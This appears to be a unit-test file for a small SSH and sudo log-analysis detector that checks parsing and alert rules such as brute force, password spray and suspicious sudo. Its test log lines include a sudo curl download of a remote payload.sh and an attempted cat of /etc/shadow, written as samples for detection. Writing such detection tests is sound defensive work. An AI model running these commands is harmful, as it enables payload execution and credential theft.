"""Unit tests: parser coverage + end-to-end detection of the demo scenario.

Run:  python3 tests/test_minisoc.py
"""

import sys
import tempfile
import unittest
from datetime import datetime, timedelta
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

from minisoc.demo import build_scenario
from minisoc.engine import Engine
from minisoc.parser import parse_line
from minisoc.store import Store


class TestParser(unittest.TestCase):
    def test_failed_password(self):
        e = parse_line("Dec  3 04:12:44 kali sshd[1234]: Failed password for admin from 10.0.0.5 port 4432 ssh2")
        self.assertEqual(e["event_type"], "login_failed")
        self.assertEqual(e["user"], "admin")
        self.assertEqual(e["ip"], "10.0.0.5")

    def test_invalid_user(self):
        e = parse_line("Dec  3 04:12:44 kali sshd[1234]: Invalid user oracle from 10.0.0.5 port 4432")
        self.assertEqual(e["event_type"], "invalid_user")
        self.assertEqual(e["user"], "oracle")

    def test_failed_invalid_user(self):
        e = parse_line("Dec  3 04:12:44 kali sshd[1234]: Failed password for invalid user oracle from 10.0.0.5 port 4432 ssh2")
        self.assertEqual(e["event_type"], "invalid_user")

    def test_accepted(self):
        e = parse_line("Dec  3 04:12:44 kali sshd[1234]: Accepted publickey for mina from 192.168.1.15 port 51000 ssh2")
        self.assertEqual(e["event_type"], "login_success")
        self.assertEqual(e["ip"], "192.168.1.15")

    def test_iso_timestamp(self):
        e = parse_line("2026-12-03T04:12:44+02:00 kali sshd[1]: Failed password for root from 1.2.3.4 port 22 ssh2")
        self.assertEqual(e["timestamp"], datetime(2026, 12, 3, 4, 12, 44))

    def test_sudo_command(self):
        e = parse_line("Dec  3 04:12:44 kali sudo:    mina : TTY=pts/0 ; PWD=/home/mina ; USER=root ; COMMAND=/usr/bin/apt update")
        self.assertEqual(e["event_type"], "sudo_command")
        self.assertIn("apt update", e["details"]["command"])

    def test_sudo_failed(self):
        e = parse_line("Dec  3 04:12:44 kali sudo:    admin : 3 incorrect password attempts ; TTY=pts/2 ; PWD=/home/admin ; USER=root ; COMMAND=/bin/cat /etc/shadow")
        self.assertEqual(e["event_type"], "sudo_failed")
        self.assertEqual(e["details"]["attempts"], 3)

    def test_noise_is_ignored(self):
        self.assertIsNone(parse_line("Dec  3 04:12:44 kali CRON[1]: pam_unix(cron:session): session opened for user root"))
        self.assertIsNone(parse_line(""))
        self.assertIsNone(parse_line("this is not a log line"))

    def test_useradd(self):
        e = parse_line("Dec  3 04:12:44 kali useradd[123]: new user: name=backup2, UID=1002, GID=1002, home=/home/backup2, shell=/bin/bash")
        self.assertEqual(e["event_type"], "account_created")
        self.assertEqual(e["user"], "backup2")

    def test_usermod_group(self):
        e = parse_line("Dec  3 04:12:44 kali usermod[123]: add 'backup2' to group 'sudo'")
        self.assertEqual(e["event_type"], "account_modified")
        self.assertEqual(e["details"]["group"], "sudo")

    def test_su_success_and_failed(self):
        e = parse_line("Dec  3 04:12:44 kali su[123]: Successful su for root by admin")
        self.assertEqual(e["event_type"], "su_success")
        self.assertEqual(e["details"]["by"], "admin")
        e = parse_line("Dec  3 04:12:44 kali su[123]: pam_unix(su:auth): authentication failure; logname=a uid=1 euid=0 tty=pts/2 ruser=a rhost= user=root")
        self.assertEqual(e["event_type"], "su_failed")

    def test_connection_and_maxauth(self):
        e = parse_line("Dec  3 04:12:44 kali sshd[123]: Connection from 10.0.0.5 port 60000")
        self.assertEqual(e["event_type"], "ssh_connection")
        e = parse_line("Dec  3 04:12:44 kali sshd[123]: error: maximum authentication attempts exceeded for root from 10.0.0.5 port 47100 ssh2 [preauth]")
        self.assertEqual(e["event_type"], "max_auth_exceeded")
        e = parse_line("Dec  3 04:12:44 kali sshd[123]: Did not receive identification string from 10.0.0.5 port 60100")
        self.assertEqual(e["event_type"], "scanner_probe")

    def test_crontab_and_passwd(self):
        e = parse_line("Dec  3 04:12:44 kali crontab[123]: (root) REPLACE (root)")
        self.assertEqual(e["event_type"], "cron_modified")
        e = parse_line("Dec  3 04:12:44 kali passwd[123]: password for 'backup2' changed by 'root'")
        self.assertEqual(e["event_type"], "password_changed")
        self.assertEqual(e["details"]["by"], "root")


class TestDetection(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.store = Store(Path(self.tmp.name) / "t.db")
        self.engine = Engine(self.store)

    def tearDown(self):
        self.store.close()
        self.tmp.cleanup()

    def alerts_by_rule(self):
        out = {}
        for a in self.store.recent_alerts(1000):
            out.setdefault(a["rule"], []).append(a)
        return out

    def test_demo_scenario_detections(self):
        self.engine.process_text("\n".join(build_scenario()))
        rules = self.alerts_by_rule()
        # the scenario must trigger the headline detections
        self.assertIn("ssh_brute_force", rules)
        self.assertIn("user_enumeration", rules)
        self.assertIn("breach_after_brute_force", rules)
        self.assertIn("root_login_attempt", rules)
        self.assertIn("sudo_brute", rules)
        self.assertIn("unusual_hours", rules)
        # the deep-analysis rules must also fire on the extended scenario
        self.assertIn("password_spray", rules)
        self.assertIn("connection_flood", rules)
        self.assertIn("scanner_probe", rules)
        self.assertIn("max_auth_attempts", rules)
        self.assertIn("suspicious_sudo", rules)
        self.assertIn("account_created", rules)
        self.assertIn("account_modified_privgroup", rules)
        self.assertIn("cron_modified", rules)
        self.assertIn("password_changed_other", rules)
        self.assertIn("su_brute", rules)
        self.assertIn("su_to_root", rules)
        # brute force alert is critical
        self.assertEqual(rules["ssh_brute_force"][0]["severity"], "critical")
        # every alert carries a MITRE technique
        for rule_alerts in rules.values():
            for a in rule_alerts:
                import json as _json
                ev = a["evidence"]
                if isinstance(ev, str):
                    ev = _json.loads(ev or "{}")
                self.assertTrue(ev.get("mitre"), f"no mitre on {a['rule']}")

    def test_brute_force_threshold(self):
        base = datetime.now()
        lines = []
        for i in range(4):   # below threshold - no alert
            t = base + timedelta(seconds=i)
            lines.append(t.strftime("%b %d %H:%M:%S") +
                         f" kali sshd[1]: Failed password for admin from 9.9.9.9 port {1000+i} ssh2")
        self.engine.process_text("\n".join(lines))
        self.assertEqual(self.alerts_by_rule().get("ssh_brute_force"), None)
        t = base + timedelta(seconds=4)
        self.engine.process_line(t.strftime("%b %d %H:%M:%S") +
                                 " kali sshd[1]: Failed password for admin from 9.9.9.9 port 1004 ssh2")
        self.assertTrue(self.alerts_by_rule().get("ssh_brute_force"))

    def test_single_failures_no_false_positive(self):
        base = datetime.now()
        for i in range(3):
            t = base - timedelta(hours=i + 1)
            self.engine.process_line(t.strftime("%b %d %H:%M:%S") +
                                     f" kali sshd[1]: Failed password for mina from 192.168.1.15 port {2000+i} ssh2")
        self.assertEqual(self.store.stats()["total_alerts"], 0)

    def test_suspicious_sudo_download_execute(self):
        self.engine.process_line("Dec  3 04:12:44 kali sudo:    admin : TTY=pts/2 ; PWD=/home/admin ; USER=root ; COMMAND=/usr/bin/curl http://185.220.101.4/payload.sh -o /tmp/p.sh")
        rules = self.alerts_by_rule()
        self.assertIn("suspicious_sudo", rules)
        self.assertEqual(rules["suspicious_sudo"][0]["severity"], "high")

    def test_benign_sudo_no_alert(self):
        self.engine.process_line("Dec  3 04:12:44 kali sudo:    mina : TTY=pts/0 ; PWD=/home/mina ; USER=root ; COMMAND=/usr/bin/apt update")
        self.assertNotIn("suspicious_sudo", self.alerts_by_rule())

    def test_password_spray_not_bruteforce_fp(self):
        base = datetime.now()
        for i, u in enumerate(["u1", "u2", "u3", "u4", "u5", "u6", "u7", "u8", "u9"]):
            t = base + timedelta(seconds=i * 10)
            self.engine.process_line(t.strftime("%b %d %H:%M:%S") +
                                     f" kali sshd[1]: Failed password for {u} from 8.8.8.8 port {3000+i} ssh2")
        rules = self.alerts_by_rule()
        self.assertIn("password_spray", rules)

    def test_concurrent_account_use(self):
        base = datetime.now()
        # seed enough history so first_seen_ip does not swallow the test
        for i in range(25):
            t = base - timedelta(hours=2) + timedelta(seconds=i)
            self.engine.process_line(t.strftime("%b %d %H:%M:%S") +
                                     f" kali sshd[1]: Failed password for x from 7.7.7.7 port {100+i} ssh2")
        self.engine.process_line(base.strftime("%b %d %H:%M:%S") +
                                 " kali sshd[1]: Accepted password for mina from 1.1.1.1 port 5000 ssh2")
        self.engine.process_line((base + timedelta(minutes=2)).strftime("%b %d %H:%M:%S") +
                                 " kali sshd[1]: Accepted password for mina from 2.2.2.2 port 5001 ssh2")
        self.assertIn("concurrent_account_use", self.alerts_by_rule())

    def test_incident_correlation(self):
        from minisoc.incidents import build_incidents
        self.engine.process_text("\n".join(build_scenario()))
        incidents = build_incidents(self.store)
        self.assertTrue(incidents)
        top = incidents[0]
        self.assertTrue(top["techniques"])
        self.assertTrue(top["timeline"])
        self.assertTrue(top["actions"])


if __name__ == "__main__":
    unittest.main(verbosity=2)
